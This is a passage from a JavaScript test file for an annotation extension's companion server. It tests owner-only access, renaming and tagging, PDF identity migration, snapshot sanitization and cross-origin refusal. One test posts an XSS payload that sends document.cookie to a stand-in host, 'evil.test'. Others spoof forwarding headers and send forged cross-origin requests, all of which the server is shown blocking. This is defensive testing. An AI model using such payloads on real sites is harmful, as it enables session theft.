      await POST(off.base, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test' });
      const t = (await POST(off.base, '/thread', {
        url: PAGE1, quote: 'q', prefix: '', suffix: '', msg: { text: '```python\nprint(1)\n```' },
      })).json.thread;
      const r = await POST(off.base, '/run',
        { url: PAGE1, thread_id: t.id, ts: t.msgs[0].ts, block_index: 0 });
      assert.equal(r.status, 409);
      assert.match(r.json.error, /switched off/);
      assert.equal(fs.existsSync(path.join(offDir, 'runs')), false, 'and nothing ran');
      off.proc.kill();
    });

    // --- who may run anything at all --------------------------------------
    await test('running code is the owner\'s, and only ever the owner\'s', async () => {
      const hRoot = tmpRoot('run-hosted');
      const h = await startServer({
        root: hRoot, args: ['--hosted', '--no-agents'],
        env: { PLUGIN_PASSWORD: 'guest-pw', PLUGIN_OWNER_PASSWORD: 'owner-pw' },
      });
      const R = { host: 'discuss.botference.com' };
      await POST(h.base, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test' });
      const t = (await POST(h.base, '/thread', {
        url: PAGE1, quote: 'q', prefix: '', suffix: '', msg: { text: '```python\nprint(1)\n```' },
      })).json.thread;
      const body = { url: PAGE1, thread_id: t.id, ts: t.msgs[0].ts, block_index: 0 };
      const jar = cookieJar(await FORM(h.base, '/auth', { handle: 'ada', password: 'guest-pw', next: '/pages' }, R));
      const asGuest = [
        ['a signed-in guest', { ...R, cookie: jar }],
        ['a guest on the shared password', { ...R, authorization: 'Bearer guest-pw', 'x-plugin-handle': 'ada' }],
        // the tunnel's own hop arrives from 127.0.0.1: Host and the proxy
        // headers are what separate it from the extension on this machine
        ['a request forwarded to the loopback port', { host: 'localhost', 'cf-connecting-ip': '203.0.113.9', cookie: jar }],
        ['…and one wearing only X-Forwarded-For', { host: '127.0.0.1', 'x-forwarded-for': '203.0.113.9', cookie: jar }],
      ];
      for (const [who, headers] of asGuest) {
        assert.equal((await POST(h.base, '/run', body, headers)).status, 403, who);
        assert.equal((await POST(h.base, '/run-cancel', body, headers)).status, 403, who);
        assert.equal((await GET(h.base, '/run', headers)).status, 403, `${who}: not even to ask`);
        assert.equal((await GET(h.base,
          `/run-figure?key=${crypto.createHash('sha1').update(PAGE1).digest('hex')}&run=r-aaaa-bbbbbb&name=plot.png`,
          headers)).status, 403, `${who}: and never a figure`);
      }
      assert.equal(fs.existsSync(path.join(hRoot, '.botference', 'plugin', 'runs')), false,
        'nothing a guest asked for ever started');
      // the owner, remotely, IS the owner: they authenticated as themselves
      const owner = { ...R, authorization: `Bearer ${'owner-pw'}` };
      assert.equal((await GET(h.base, '/run', owner)).status, 200,
        'the owner password works from anywhere — it is the owner');
      assert.equal((await GET(h.base, '/run')).status, 200, 'and localhost is the owner as ever');
      h.proc.kill();
    });
  }

  // --- organising the archive: kinds, names and tags ---------------------
  // Three small things about a RECORD rather than about a conversation: what
  // sort of document it is (so a list can be filtered), what the reader calls
  // it, and what they filed it under.
  {
    const oRoot = tmpRoot('organise');
    const oDir = path.join(oRoot, '.botference', 'plugin');
    fs.mkdirSync(oDir, { recursive: true });
    fs.writeFileSync(path.join(oDir, 'config.json'),
      JSON.stringify({ vault_path: vault, export_folder: 'Web Clippings', author: 'angadh' }, null, 2));
    const o = await startServer({ root: oRoot, args: ['--no-agents'] });
    const ART = 'https://ledger.test/2026/the-quiet-line';
    const PDF = 'https://arxiv.example/papers/2601.01234v2.pdf';
    const DOC = 'https://docs.google.com/document/d/1a2b3c4d5e6f7g8h/edit';
    const idx = async () => (await GET(o.base, '/index')).json;
    const rec = async u => (await GET(o.base, `/page?url=${encodeURIComponent(u)}`)).json;
    const key = u => crypto.createHash('sha1').update(u).digest('hex');

    await test('a page record knows what kind of document it is', async () => {
      // the adapter says so, on every visit — that is the authoritative answer
      await POST(o.base, '/page', { url: PDF, title: '2601.01234v2.pdf', site: 'arxiv.example', kind: 'pdf' });
      await POST(o.base, '/page', { url: DOC, title: 'Draft — chapter 3', site: 'docs.google.com', kind: 'gdocs' });
      await POST(o.base, '/page', { url: ART, title: 'The Quiet Line', site: 'ledger.test', kind: 'article' });
      assert.equal((await rec(PDF)).kind, 'pdf');
      assert.equal((await rec(DOC)).kind, 'gdocs');
      assert.equal((await rec(ART)).kind, 'article');
      const map = await idx();
      assert.deepEqual([map[key(PDF)].kind, map[key(DOC)].kind, map[key(ART)].kind],
        ['pdf', 'gdocs', 'article'], 'and the index carries it, which is what the lists read');
      // nonsense from a hand-edited client never becomes a kind
      await POST(o.base, '/page', { url: ART, title: 'The Quiet Line', kind: 'spreadsheet' });
      assert.equal((await rec(ART)).kind, 'article');
    });

    await test('a record written before kinds existed answers from its url', async () => {
      // exactly what is on disk for every page annotated before this shipped:
      // no `kind` on the record, and no `kind` on its index row
      const OLD_PDF = 'https://papers.example/old/2019-report.pdf';
      const OLD_DOC = 'https://docs.google.com/document/d/zzzzzzzzzz/edit';
      const OLD_ART = 'https://ledger.test/2019/an-old-piece';
      const map = {};
      for (const [u, title] of [[OLD_PDF, '2019-report.pdf'], [OLD_DOC, 'An old doc'], [OLD_ART, 'An old piece']]) {
        const k = key(u);
        fs.writeFileSync(path.join(oDir, 'pages', `${k}.json`), JSON.stringify({
          version: 1, url: u, title, site: 'x', created_at: '2019-01-01T00:00:00.000Z',
          updated_at: '2019-01-01T00:00:00.000Z', session_id: null, threads: [], page_chat: [],
        }));
        map[k] = { url: u, title, threads: 0, has_session: false, updated_at: '2019-01-01T00:00:00.000Z' };
      }
      const live = await idx();
      fs.writeFileSync(path.join(oDir, 'index.json'), JSON.stringify({ ...live, ...map }));
      assert.equal((await rec(OLD_PDF)).kind, 'pdf', 'a .pdf url is a PDF');
      assert.equal((await rec(OLD_DOC)).kind, 'gdocs', 'a Google Docs url is a Doc');
      assert.equal((await rec(OLD_ART)).kind, 'article', 'and everything else is honestly an article');
      const after = await idx();
      assert.deepEqual([after[key(OLD_PDF)].kind, after[key(OLD_DOC)].kind, after[key(OLD_ART)].kind],
        ['pdf', 'gdocs', 'article'], 'the index backfills on the way out, without a migration');
    });

    await test('POST /rename-page names a page, everywhere, and gives the name back', async () => {
      const r = await POST(o.base, '/rename-page', { url: PDF, title: '  Kolmogorov   flows  ' });
      assert.equal(r.status, 200);
      assert.equal(r.json.title, 'Kolmogorov flows', 'trimmed and collapsed');
      const page = await rec(PDF);
      assert.equal(page.custom_title, 'Kolmogorov flows');
      assert.equal(page.title, '2601.01234v2.pdf', 'the page\'s own name is kept underneath');
      assert.equal((await idx())[key(PDF)].title, 'Kolmogorov flows', 'the index is what every list draws');
      // a revisit refreshes the scraped title and must never undo the rename
      await POST(o.base, '/page', { url: PDF, title: '2601.01234v2.pdf', kind: 'pdf' });
      assert.equal((await rec(PDF)).custom_title, 'Kolmogorov flows');
      // …and emptying it is the way back
      const back = await POST(o.base, '/rename-page', { url: PDF, title: '   ' });
      assert.equal(back.json.title, '2601.01234v2.pdf');
      assert.equal((await rec(PDF)).custom_title, null);
      await POST(o.base, '/rename-page', { url: PDF, title: 'Kolmogorov flows' });
      const gone = await POST(o.base, '/rename-page', { url: 'https://nowhere.test/x', title: 'x' });
      assert.equal(gone.status, 404);
    });

    await test('POST /tag-page normalises what it stores', async () => {
      const r = await POST(o.base, '/tag-page', {
        url: PDF,
        tags: ['  fluids ', '#turbulence', 'Fluids', 'FLUIDS', '', '   ', 'read  later',
          'x'.repeat(60), 1, null, {}, 'a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j', 'k'],
      });
      assert.equal(r.status, 200);
      const tags = r.json.tags;
      assert.equal(tags[0], 'fluids', 'trimmed');
      assert.equal(tags[1], 'turbulence', 'a leading # is Obsidian\'s spelling, not ours');
      assert.equal(tags.filter(t => t.toLowerCase() === 'fluids').length, 1, 'deduped case-insensitively');
      assert.equal(tags[2], 'read later', 'internal whitespace collapsed');
      assert.ok(tags.every(t => t.length <= 40), 'each one capped');
      assert.ok(tags.length <= 12, 'and the list capped');
      assert.deepEqual((await rec(PDF)).tags, tags);
      assert.deepEqual((await idx())[key(PDF)].tags, tags, 'the index carries them, for the filter');
      // a page with none carries no tags key in the index at all
      assert.equal((await idx())[key(ART)].tags, undefined);
      // …and clearing them is sending none
      await POST(o.base, '/tag-page', { url: PDF, tags: [] });
      assert.deepEqual((await rec(PDF)).tags, []);
      assert.equal((await idx())[key(PDF)].tags, undefined);
      await POST(o.base, '/tag-page', { url: PDF, tags: ['fluids', 'turbulence'] });
      // the reading room sends one comma-separated field, and means the same thing
      const formed = await POST(o.base, '/tag-page', { url: DOC, tags: 'chapter 3, drafts , drafts' });
      assert.deepEqual(formed.json.tags, ['chapter 3', 'drafts']);
    });

    await test('the library is not a page to be renamed or tagged', async () => {
      await POST(o.base, '/reply', { url: 'bfp://library', thread_id: '__page__', text: 'what have I read?' });
      for (const route of ['/rename-page', '/tag-page']) {
        const r = await POST(o.base, route, { url: 'bfp://library', title: 'Archive', tags: ['x'] });
        assert.equal(r.status, 400, route);
      }
    });

    await test('a page event is broadcast for a rename and for a tag', async () => {
      const es = openEvents(o.base);
      await waitFor(() => es.events.some(e => e.type === 'hello'), 'sse hello');
      const before = es.events.length;
      await POST(o.base, '/rename-page', { url: ART, title: 'The Quiet Line, revisited' });
      await POST(o.base, '/tag-page', { url: ART, tags: ['rail'] });
      await waitFor(() => es.events.slice(before).filter(e => e.type === 'page' && e.url === ART).length === 2,
        'both edits reach every open list');
      es.close();
    });

    // A PDF on the reader's own disk is identified by the SHA-256 of its bytes
    // (`bfp-pdf://sha256/<hex>`, adapters.js) rather than by a path, so that
    // moving or renaming the file keeps the comments. To this server that is
    // simply a url — which is a claim worth proving rather than assuming, since
    // "identity is a string" is exactly the sort of thing that turns out to
    // have an `https?` regex hiding behind it. One round trip, every route the
    // extension uses.
    await test('a local PDF is a page like any other, filed under its bytes', async () => {
      const LOCAL = 'bfp-pdf://sha256/' + 'c'.repeat(64);
      const up = await POST(o.base, '/page', {
        url: LOCAL, title: 'The Quiet Machine', site: 'local pdf', kind: 'pdf',
        file_name: 'The Quiet Machine.pdf',
      });
      assert.equal(up.status, 200);
      assert.equal(up.json.url, LOCAL, 'normUrl leaves the pseudo-url byte-identical');
      assert.equal(up.json.site, 'local pdf', 'and not "sha256", which is what a hostname would say');
      assert.equal(up.json.file_name, 'The Quiet Machine.pdf');
      assert.equal(up.json.kind, 'pdf');

      const t = await POST(o.base, '/thread', {
        url: LOCAL, quote: 'control without possession', prefix: '', suffix: '',
        page: 3, msg: { text: 'the thesis, in five words' },
      });
      assert.equal(t.status, 200);
      assert.equal(t.json.thread.page, 3);
      const snap = await POST(o.base, '/snapshot', {
        url: LOCAL, html: '<section><h2>Page 3</h2><p>control without possession</p></section>',
      });
      assert.equal(snap.json.stored, true, 'the phone reads the text, never the file');
      assert.equal((await POST(o.base, '/rename-page', { url: LOCAL, title: 'Quiet' })).json.title, 'Quiet');
      assert.deepEqual((await POST(o.base, '/tag-page', { url: LOCAL, tags: ['control'] })).json.tags, ['control']);

      const row = (await idx())[key(LOCAL)];
      assert.equal(row.kind, 'pdf');
      assert.equal(row.title, 'Quiet', 'the rename is what every list draws');
      assert.deepEqual(row.tags, ['control']);

      // …and the reading room serves it: a heading that is not a link, because
      // the identity is not an address anybody could follow
      const p = await GET(o.base, `/p/${key(LOCAL)}`);
      assert.equal(p.status, 200);
      assert.ok(p.body.includes('<h1>Quiet</h1>'), 'no dead <a> around the name');
      assert.equal((await GET(o.base, `/a/${key(LOCAL)}`)).status, 200);
      const pages = await GET(o.base, '/pages');
      assert.ok(pages.body.includes('on your Mac'), 'the list says where it is, not 64 hex characters');
      assert.ok(!pages.body.includes('bfp-pdf://'), 'and never shows the hash');

      // the note: filed under the identity (which is what a re-export matches
      // on) and naming the file, which is the only part a person can use
      const ex = await POST(o.base, '/export', { url: LOCAL });
      assert.equal(ex.status, 200);
      const note = fs.readFileSync(ex.json.path, 'utf8');
      assert.ok(note.includes(`url: ${LOCAL}`), note);
      assert.ok(note.includes('file: The Quiet Machine.pdf'), note);
      assert.ok(note.includes('# Quiet'), note);
      assert.ok(note.includes('> — p. 3'), note);

      // the same file, opened again from somewhere else on the disk under
      // another name: the same page, the same comments, and the new name
      const again = await POST(o.base, '/page', {
        url: LOCAL, title: 'The Quiet Machine', site: 'local pdf', kind: 'pdf',
        file_name: 'quiet-machine-final.pdf',
      });
      assert.equal(again.json.threads.length, 1, 'the comment made before the move is still there');
      assert.equal(again.json.custom_title, 'Quiet', 'and the rename survived it');
      assert.equal(again.json.file_name, 'quiet-machine-final.pdf', 'under whatever it is called now');
    });

    // The Adobe incident, end to end over HTTP. A record filed under the
    // file's BYTES, then the file re-saved by Acrobat: the new bytes match
    // nothing the companion ever saw — but the WORDS still do, and the
    // companion recomputes their hash from the snapshot it kept. The first
    // ask under the text identity migrates the record, chat and all.
    await test('an old byte-hash record is adopted onto the text identity, chat intact', async () => {
      const OLDPDF = 'bfp-pdf://sha256/' + 'd'.repeat(64);
      await POST(o.base, '/page', {
        url: OLDPDF, title: 'Boundary Layers', site: 'local pdf', kind: 'pdf',
        file_name: 'boundary.pdf',
      });
      const t = await POST(o.base, '/thread', {
        url: OLDPDF, quote: 'the log law', prefix: '', suffix: '', msg: { text: 'check this' },
      });
      await POST(o.base, '/reply', { url: OLDPDF, thread_id: t.json.thread.id, text: 'second thought' });
      await POST(o.base, '/tag-page', { url: OLDPDF, tags: ['fluids'] });
      await POST(o.base, '/snapshot', {
        url: OLDPDF,
        html: '<section><h2>Page 1</h2><p>the log law of the wall<br>holds in the overlap region</p></section>',
      });
      // what the viewer hashes: the same lines, normalized — page labels are
      // the viewer's chrome and are not part of the words
      const norm = 'the log law of the wall holds in the overlap region';
      const TEXTURL = 'bfp-pdf://text/' + crypto.createHash('sha256').update(norm).digest('hex');
      const adopted = await rec(TEXTURL);          // GET /page — the first ask migrates
      assert.equal(adopted.url, TEXTURL, 'the record answers under the text identity');
      assert.equal(adopted.threads[0].msgs.length, 2, 'the chat came whole');
      assert.deepEqual(adopted.tags, ['fluids'], 'tags too');
      assert.equal(adopted.file_name, 'boundary.pdf');
      assert.deepEqual(adopted.prior_urls, [OLDPDF], 'and it remembers what it used to be called');
      const map = await idx();
      assert.ok(map[key(TEXTURL)], 'the index row moved');
      assert.equal(map[key(OLDPDF)], undefined, 'and the old row went with it');
      assert.equal((await rec(OLDPDF)).page, null, 'nothing files under the dead bytes any more');
      // the snapshot moved with the record: the phone still reads the paper
      const a = await GET(o.base, `/a/${key(TEXTURL)}`);
      assert.equal(a.status, 200);
      assert.ok(a.body.includes('log law of the wall'), 'served under the new key');
      // asking again is a plain read, not a second migration
      assert.equal((await rec(TEXTURL)).url, TEXTURL);
      // …and a text hash nothing matches adopts nothing and creates nothing
      const stranger = 'bfp-pdf://text/' + crypto.createHash('sha256').update('entirely other words').digest('hex');
      assert.equal((await rec(stranger)).page, null, 'a revised document is a fresh page, not a graft');
    });

    // A rename that costs the vault a duplicate is a rename not worth having —
    // the same rule for an identity migration: the note the byte-hash identity
    // wrote is REPLACED, found through prior_urls, never " (2)"-ed.
    await test('the Obsidian note follows an adoption instead of duplicating', async () => {
      const OLD2 = 'bfp-pdf://sha256/' + 'e'.repeat(64);
      await POST(o.base, '/page', { url: OLD2, title: 'Vortex Shedding', site: 'local pdf', kind: 'pdf' });
      await POST(o.base, '/thread', {
        url: OLD2, quote: 'Strouhal', prefix: '', suffix: '', msg: { text: 'a note' },
      });
      await POST(o.base, '/snapshot', {
        url: OLD2, html: '<section><h2>Page 1</h2><p>the Strouhal number stays near 0.2</p></section>',
      });
      const first = await POST(o.base, '/export', { url: OLD2 });
      assert.equal(first.status, 200);
      const T2 = 'bfp-pdf://text/' +
        crypto.createHash('sha256').update('the Strouhal number stays near 0.2').digest('hex');
      assert.equal((await rec(T2)).url, T2, 'adopted');
      const second = await POST(o.base, '/export', { url: T2 });
      assert.equal(second.json.path, first.json.path, 'one page, one note, whatever it was keyed by');
      const note = fs.readFileSync(second.json.path, 'utf8');
      assert.ok(note.includes(`url: ${T2}`), 'the frontmatter carries the current identity');
      assert.ok(!fs.existsSync(first.json.path.replace(/\.md$/, ' (2).md')), 'no variant was minted');
    });

    // Lazy persistence, the companion's half: reads never create. The
    // extension no longer POSTs /page on a visit, so the only thing left that
    // could quietly file a browsing history is a read path that writes — and
    // there isn't one.
    await test('a page nobody acted on has no record, no row, and 404s by key', async () => {
      const GHOST = 'https://search.example/results?q=vortex';
      const gk = key(GHOST);
      assert.equal((await rec(GHOST)).page, null, 'GET /page answers null…');
      assert.equal(fs.existsSync(path.join(oDir, 'pages', `${gk}.json`)), false, '…and creates nothing');
      assert.equal((await idx())[gk], undefined, 'no index row either');
      assert.equal((await GET(o.base, `/p/${gk}`)).status, 404, 'the conversation view says unknown');
      assert.equal((await GET(o.base, `/a/${gk}`)).status, 404, 'so does the article view');
    });
    o.proc.kill();

    // --- and both are the OWNER's ----------------------------------------
    await test('renaming and tagging are owner-only, through every guest shape', async () => {
      const hRoot = tmpRoot('organise-hosted');
      const h = await startServer({
        root: hRoot, args: ['--hosted', '--no-agents'],
        env: { PLUGIN_PASSWORD: 'guest-pw', PLUGIN_OWNER_PASSWORD: 'owner-pw' },
      });
      const R = { host: 'discuss.botference.com' };
      await POST(h.base, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test', kind: 'article' });
      const jar = cookieJar(await FORM(h.base, '/auth', { handle: 'ada', password: 'guest-pw', next: '/pages' }, R));
      const asGuest = [
        ['a signed-in guest', { ...R, cookie: jar }],
        ['a guest on the shared password', { ...R, authorization: 'Bearer guest-pw', 'x-plugin-handle': 'ada' }],
        // the tunnel's hop arrives from 127.0.0.1 like the extension's: Host
        // and the Cloudflare headers are the whole of the difference
        ['a request forwarded to the loopback port', { host: 'localhost', 'cf-connecting-ip': '203.0.113.9', cookie: jar }],
        ['…and one wearing only X-Forwarded-For', { host: '127.0.0.1', 'x-forwarded-for': '203.0.113.9', cookie: jar }],
      ];
      for (const [who, headers] of asGuest) {
        const ren = await POST(h.base, '/rename-page', { url: PAGE1, title: 'ada was here' }, headers);
        assert.equal(ren.status, 403, who);
        assert.deepEqual(ren.json, { ok: false, error: 'owner only — ask the owner to do that' }, who);
        const tag = await POST(h.base, '/tag-page', { url: PAGE1, tags: ['ada'] }, headers);
        assert.equal(tag.status, 403, who);
      }
      const still = (await GET(h.base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      assert.equal(still.custom_title, undefined, 'nothing a guest asked for was stored');
      assert.equal(still.tags, undefined);
      // the owner, remotely, is the owner
      const owner = { ...R, authorization: 'Bearer owner-pw' };
      assert.equal((await POST(h.base, '/rename-page', { url: PAGE1, title: 'Renamed remotely' }, owner)).status, 200);
      assert.equal((await POST(h.base, '/tag-page', { url: PAGE1, tags: ['rail'] }, owner)).status, 200);
      assert.equal((await POST(h.base, '/rename-page', { url: PAGE1, title: 'Renamed locally' })).status, 200,
        'and localhost is the owner as ever');
      // the reading room's own filters read the same rows
      const pages = await GET(h.base, '/pages?kind=article&tag=rail', { ...R, cookie: jar });
      assert.equal(pages.status, 200);
      assert.ok(pages.body.includes('Renamed locally'), 'the reader\'s name is the one the phone shows');
      const none = await GET(h.base, '/pages?kind=pdf', { ...R, cookie: jar });
      assert.ok(/Nothing here under this filter/.test(none.body), 'a filter that matches nothing says so');
      assert.ok(!/Renamed locally/.test(none.body), 'and shows nothing');
      h.proc.kill();
    });
  }

  // --- the article, readable (and markable) from a phone ------------------
  {
    const snapRoot = tmpRoot('snapshot');
    const snapDir = path.join(snapRoot, '.botference', 'plugin');
    fs.mkdirSync(snapDir, { recursive: true });
    fs.writeFileSync(path.join(snapDir, 'config.json'),
      JSON.stringify({ vault_path: vault, export_folder: 'Web Clippings', author: 'angadh' }, null, 2));
    const s = await startServer({
      root: snapRoot, args: ['--hosted', '--no-agents'],
      env: { PLUGIN_PASSWORD: 'guest-pw' },
    });
    const sb = s.base;
    const R = { host: 'discuss.botference.com' };
    const key = crypto.createHash('sha1').update(PAGE1).digest('hex');
    // the real fixture, as the extension would clone it: the whole article,
    // scripts and styling and all
    const fixture = fs.readFileSync(path.join(TEST, 'fixtures', 'article.html'), 'utf8');
    const ARTICLE = /<article[^>]*>([\s\S]*?)<\/article>/.exec(fixture)[1];
    // What the Mac's anchor.js indexes is the WHOLE page — site header, nav,
    // footer and all — while the phone only ever sees the article. Standing in
    // for buildTextIndex on both sides: strip the tags (and the non-prose
    // elements it skips), leave the words.
    const textOf = h => h
      .replace(/<(script|style)[\s\S]*?<\/\1>/gi, ' ')
      .replace(/<[^>]*>/g, ' ').replace(/&middot;/g, '·')
      .replace(/&amp;/g, '&').replace(/&nbsp;/g, ' ').replace(/\s+/g, ' ').trim();
    const WHOLE_PAGE = /<body[^>]*>([\s\S]*)<\/body>/.exec(fixture)[1];

    await POST(sb, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test' });

    let guestCookie = '';
    await test('a guest cannot rewrite the article everyone else reads', async () => {
      const jar = cookieJar(await FORM(sb, '/auth', { handle: 'ada', password: 'guest-pw', next: '/pages' }, R));
      guestCookie = jar;
      const r = await POST(sb, '/snapshot', { url: PAGE1, html: '<p>mine now</p>' }, { ...R, cookie: jar });
      assert.equal(r.status, 403);
      assert.equal(store_hasSnapshot(snapDir, key), false, 'and nothing was written');
    });

    await test('the owner\'s extension posts the article and it is sanitized on the way in', async () => {
      const r = await POST(sb, '/snapshot', { url: PAGE1, html: ARTICLE });
      assert.equal(r.status, 200);
      assert.equal(r.json.stored, true);
      assert.ok(r.json.bytes > 500, 'a real article arrived');
      const onDisk = fs.readFileSync(path.join(snapDir, 'snapshots', `${key}.html`), 'utf8');
      assert.ok(!/<script/i.test(onDisk), 'no script survived to disk');
      assert.ok(!/ on[a-z]+=/i.test(onDisk), 'and no event handler either');
      assert.ok(onDisk.includes('<p>'), 'the prose did');
    });

    await test('a snapshot posted with something nasty in it is defused, not stored raw', async () => {
      const nasty = '<p>real prose</p><script>fetch("https://evil.test/"+document.cookie)</script>'
        + '<img src=x onerror="alert(1)"><iframe src="https://evil.test/"></iframe>'
        + '<a href="javascript:alert(1)">tap</a>';
      const r = await POST(sb, '/snapshot', { url: PAGE1, html: nasty });
      assert.equal(r.json.stored, true);
      const onDisk = fs.readFileSync(path.join(snapDir, 'snapshots', `${key}.html`), 'utf8');
      assert.equal(onDisk, '<p>real prose</p><a rel="noreferrer noopener" target="_blank">tap</a>');
      // put the real article back for the rest of the block
      await POST(sb, '/snapshot', { url: PAGE1, html: ARTICLE });
    });

    await test('the article view serves the prose under a strict CSP', async () => {
      const r = await GET(sb, `/a/${key}`, { ...R, cookie: guestCookie, accept: 'text/html' });
      assert.equal(r.status, 200);
      const csp = r.headers['content-security-policy'];
      assert.match(csp, /default-src 'none'/);
      assert.match(csp, /script-src 'nonce-[A-Za-z0-9+/=]+'/, 'only scripts this page nonced');
      assert.ok(!/unsafe-inline/.test(csp), 'never unsafe-inline');
      assert.match(csp, /frame-ancestors 'none'/);
      assert.ok(r.body.includes('Sleeper services'), 'the article is there');
      assert.ok(r.body.includes('/assets/anchor.js'), 'anchored by the extension\'s own code');
      assert.ok(r.body.includes('/assets/reader.js'));
      const nonce = /script-src 'nonce-([^']+)'/.exec(csp)[1];
      assert.ok(r.body.includes(`nonce="${nonce}"`), 'and the nonce actually reaches the tags');
    });

    await test('the extension\'s anchoring code is served to the phone verbatim', async () => {
      const r = await GET(sb, '/assets/anchor.js', { ...R, cookie: guestCookie });
      assert.equal(r.status, 200);
      assert.match(r.headers['content-type'], /javascript/);
      assert.equal(r.body, fs.readFileSync(path.join(PLUGIN_DIR, 'extension', 'anchor.js'), 'utf8'),
        'byte for byte the same file the extension runs');
      assert.equal((await GET(sb, '/assets/../server.mjs', { ...R, cookie: guestCookie })).status, 404,
        'and nothing else is reachable through /assets');
    });

    await test('an unauthenticated visitor meets the gate, not the article', async () => {
      const r = await GET(sb, `/a/${key}`, { ...R, accept: 'text/html' });
      assert.equal(r.status, 401);
      assert.match(r.body, /<form method="POST" action="\/auth">/);
    });

    // THE round-trip: a highlight made on the phone, against the snapshot,
    // has to be findable in the page the Mac is looking at.
    let phoneThread = null;
    await test('a highlight made on the phone anchors in the original page', async () => {
      const snapText = textOf(fs.readFileSync(path.join(snapDir, 'snapshots', `${key}.html`), 'utf8'));
      const pageText = textOf(WHOLE_PAGE);
      assert.ok(pageText.length > snapText.length + 40,
        'the phone sees the article; the Mac sees the whole page around it');
      assert.ok(pageText.includes('Infrastructure') && !snapText.includes('Infrastructure'),
        'the site chrome is exactly the difference');
      // the phone picks a sentence out of the snapshot, exactly as reader.js does
      const at = snapText.indexOf('The economics');
      assert.ok(at > 0, 'fixture sentence present');
      const anchor = Anchor.buildAnchor(snapText, at, at + 60);
      const r = await POST(sb, '/thread', {
        url: PAGE1, quote: anchor.quote, prefix: anchor.prefix, suffix: anchor.suffix,
        msg: { text: 'read this on the train' },
      }, { ...R, cookie: guestCookie });
      assert.equal(r.status, 200);
      phoneThread = r.json.thread;
      assert.equal(phoneThread.msgs[0].author, 'ada', 'authored by whoever made it');
      // …and now the Mac, looking at the untouched article, finds it
      const found = Anchor.locate(pageText, phoneThread);
      assert.equal(found.ok, true, 'the extension would re-anchor this thread');
      assert.equal(pageText.slice(found.start, found.end).replace(/\s+/g, ' '),
        phoneThread.quote.replace(/\s+/g, ' '), 'and land on the very same words');
    });

    await test('the phone-made thread is an ordinary thread everywhere else', async () => {
      const page = (await GET(sb, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
      assert.ok(page.threads.some(t => t.id === phoneThread.id));
      const conv = await GET(sb, `/p/${key}`, { ...R, cookie: guestCookie, accept: 'text/html' });
      assert.ok(conv.body.includes('read this on the train'));
      assert.match(conv.body, new RegExp(`href="/a/${key}"`), 'and the conversation links to the article');
      const list = await GET(sb, '/pages', { ...R, cookie: guestCookie, accept: 'text/html' });
      assert.match(list.body, new RegExp(`href="/a/${key}"`), 'the list opens the article itself now');
    });

    await test('a page with no snapshot degrades to an explanation, not a broken view', async () => {
      await POST(sb, '/page', { url: PAGE2, title: 'Unsnapped', site: 'x.test' });
      const k2 = crypto.createHash('sha1').update(PAGE2).digest('hex');
      const r = await GET(sb, `/a/${k2}`, { ...R, cookie: guestCookie, accept: 'text/html' });
      assert.equal(r.status, 200);
      assert.match(r.body, /No readable copy of this article has been captured yet/);
      assert.match(r.body, /Open it once on the Mac/, 'and says what fixes it');
      assert.match(r.body, new RegExp(`href="/p/${k2}"`), 'with the comments still one tap away');
      assert.ok(!r.body.includes('/assets/reader.js'), 'no reader where there is nothing to read');
    });

    await test('deleting the page takes its snapshot with it', async () => {
      await POST(sb, '/delete-page', { url: PAGE1 });
      assert.equal(store_hasSnapshot(snapDir, key), false);
      assert.equal((await GET(sb, `/a/${key}`, { ...R, cookie: guestCookie })).status, 404);
    });

    s.proc.kill();
  }

  {
    await test('--hosted without PLUGIN_PASSWORD refuses to start', async () => {
      const bare = tmpRoot('nopw');
      const proc = spawn(process.execPath, [SERVER, '--hosted'], {
        env: { ...process.env, PORT: '0', BOTFERENCE_PROJECT_ROOT: bare, PLUGIN_PASSWORD: '', BOTFERENCE_SECRETS_DIR: tmpRoot('nopw-secrets') },
        stdio: ['ignore', 'pipe', 'pipe'],
      });
      spawned.push(proc);
      let err = '';
      proc.stderr.on('data', d => { err += d; });
      const code = await new Promise(r => proc.on('exit', r));
      assert.equal(code, 1);
      assert.match(err, /--hosted requires PLUGIN_PASSWORD/);
    });
  }

  await test('a local companion answers no preflight and sets no CORS header', async () => {
    const r = await request(base, 'OPTIONS', '/reply', undefined, { origin: 'chrome-extension://abc' });
    assert.equal(r.status, 404);
    assert.equal(r.headers['access-control-allow-origin'], undefined);
    const g = await GET(base, '/index');
    assert.equal(g.headers['access-control-allow-origin'], undefined, 'never in local mode');
    const e = await GET(base, '/index', { origin: 'chrome-extension://abc' });
    assert.equal(e.status, 200, 'the extension passes');
    assert.equal(e.headers['access-control-allow-origin'], undefined, 'and still no CORS header locally');
  });

  await test('a local companion refuses a request from another website (403, no CORS header)', async () => {
    for (const [method, p, body] of [['GET', '/index'], ['POST', '/reply', { url: PAGE1, thread_id: '__page__', text: 'csrf' }],
      ['OPTIONS', '/reply']]) {
      const r = await request(base, method, p, body, { origin: 'https://evil.test' });
      assert.equal(r.status, 403, `${method} ${p}`);
      assert.equal(r.headers['access-control-allow-origin'], undefined);
    }
    const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    assert.ok(!JSON.stringify(page || {}).includes('"csrf"'), 'nothing was written');
    // a foreign page cannot open the event socket either
    const ws = await new Promise(resolve => {
      const { hostname, port } = new URL(base);
      const sock = net.connect(Number(port), hostname, () => sock.write(
        `GET /ws HTTP/1.1\r\nHost: ${hostname}:${port}\r\nOrigin: https://evil.test\r\nUpgrade: websocket\r\n`
        + `Connection: Upgrade\r\nSec-WebSocket-Key: ${crypto.randomBytes(16).toString('base64')}\r\nSec-WebSocket-Version: 13\r\n\r\n`));
      let buf = '';
      sock.on('data', d => { buf += d; if (buf.includes('\r\n')) { sock.destroy(); resolve(buf.split('\r\n')[0]); } });
      sock.on('error', () => resolve(buf.split('\r\n')[0]));
    });
    assert.match(ws, / 401 /, 'the socket refuses a foreign origin');
  });

  await test('bodies are JSON except on the reading room\'s form routes', async () => {
    const plain = await request(base, 'POST', '/page', undefined, { 'content-type': 'text/plain' },
      JSON.stringify({ url: PAGE1, title: TITLE1, site: 'ledger.test' }));
    assert.equal(plain.status, 415, 'text/plain is what a foreign page can send without asking');
    const form = await FORM(base, '/page', { url: PAGE1, title: 'renamed by a form' });
